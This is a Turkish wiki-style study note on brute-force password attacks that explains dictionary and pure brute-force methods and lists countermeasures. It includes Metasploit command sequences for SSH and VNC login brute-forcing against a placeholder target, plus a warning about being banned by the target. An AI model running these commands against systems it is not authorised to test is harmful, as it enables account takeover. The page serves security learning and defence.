---
baslik: "Kaba Kuvvet Saldırısı"
etiketler: [brute-force, parola-kirma, dictionary, saldiri]
kategori: kavram
olusturulma: 2026-04-10
guncelleme: 2026-04-10
kaynak_sayisi: 3
ilgili_kaynaklar: [87 SSH.txt, 88 VNC.txt, 55 Wordlist Alternatifleri.txt]
---

# Kaba Kuvvet Saldırısı (Brute Force Attack)

Kaba kuvvet saldırısı, bir sisteme erişim sağlamak için olası tüm kullanıcı adı ve parola kombinasyonlarını sistematik olarak deneme yöntemidir.

## Türleri

### 1. Sözlük Saldırısı (Dictionary Attack)
Hazır bir [[wordlist]] dosyasındaki parolaları tek tek dener. Daha hızlı ve gerçekçi sonuçlar verir.

### 2. Tam Kaba Kuvvet (Pure Brute Force)
Tüm olası karakter kombinasyonlarını dener (Crunch gibi araçlarla). Çok uzun sürer ama teorik olarak her parolayı bulabilir.

## Metasploit ile Brute Force

[[metasploit]] içinde servise özel brute-force modülleri bulunur:

### SSH Login Saldırısı
```
use auxiliary/scanner/ssh/ssh_login
set RHOSTS <hedef_ip>
set USERNAME <kullanici_adi>
set PASS_FILE /home/kali/passwords.txt
set VERBOSE true
exploit
```

### VNC Login Saldırısı
```
use auxiliary/scanner/vnc/vnc_login
set RHOSTS <hedef_ip>
exploit
```

> ⚠️ Brute force saldırılarında hedef tarafından **banlanma** riski vardır. Çok hızlı istek gönderilmesi rate-limit mekanizmalarını tetikleyebilir.

## Karşı Önlemler

- Karmaşık ve uzun parolalar kullanmak
- Rate limiting (deneme sınırı) uygulamak
- Hesap kilitleme politikaları
- İki faktörlü doğrulama ([[iki-faktorlu-dogrulama]])

## İlgili Sayfalar

- [[wordlist]]
- [[kriptografi-hash]]
- [[hashcat]]
- [[metasploit]]
- [[iki-faktorlu-dogrulama]]
